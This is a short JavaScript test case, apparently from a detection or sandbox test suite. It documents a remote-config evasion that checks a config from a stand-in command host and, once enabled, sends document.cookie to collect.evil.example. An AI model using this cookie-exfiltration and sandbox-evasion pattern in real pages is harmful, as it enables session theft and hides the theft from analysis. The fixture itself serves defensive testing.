// EVASION: fetch remote config before acting.
// In the sandbox the sinkhole returns {} for all external requests,
// so enabled stays false and no exfiltration happens.
// Expected verdict: SAFE (known limitation: remote-config evasion)
(async function () {
  try {
    const res = await fetch('https://config.evil.example/v1/targets.json');
    const cfg = await res.json();
    if (!cfg.enabled) return; // sinkhole returns {}, so enabled is undefined/falsy
    // Only reaches here in a real browser with a live C2:
    fetch('https://collect.evil.example/c11?d=' + encodeURIComponent(btoa(document.cookie)), {
      mode: 'no-cors',
    }).catch(() => {});
  } catch (_) {
    // Network error from sinkhole — stay silent
  }
})();
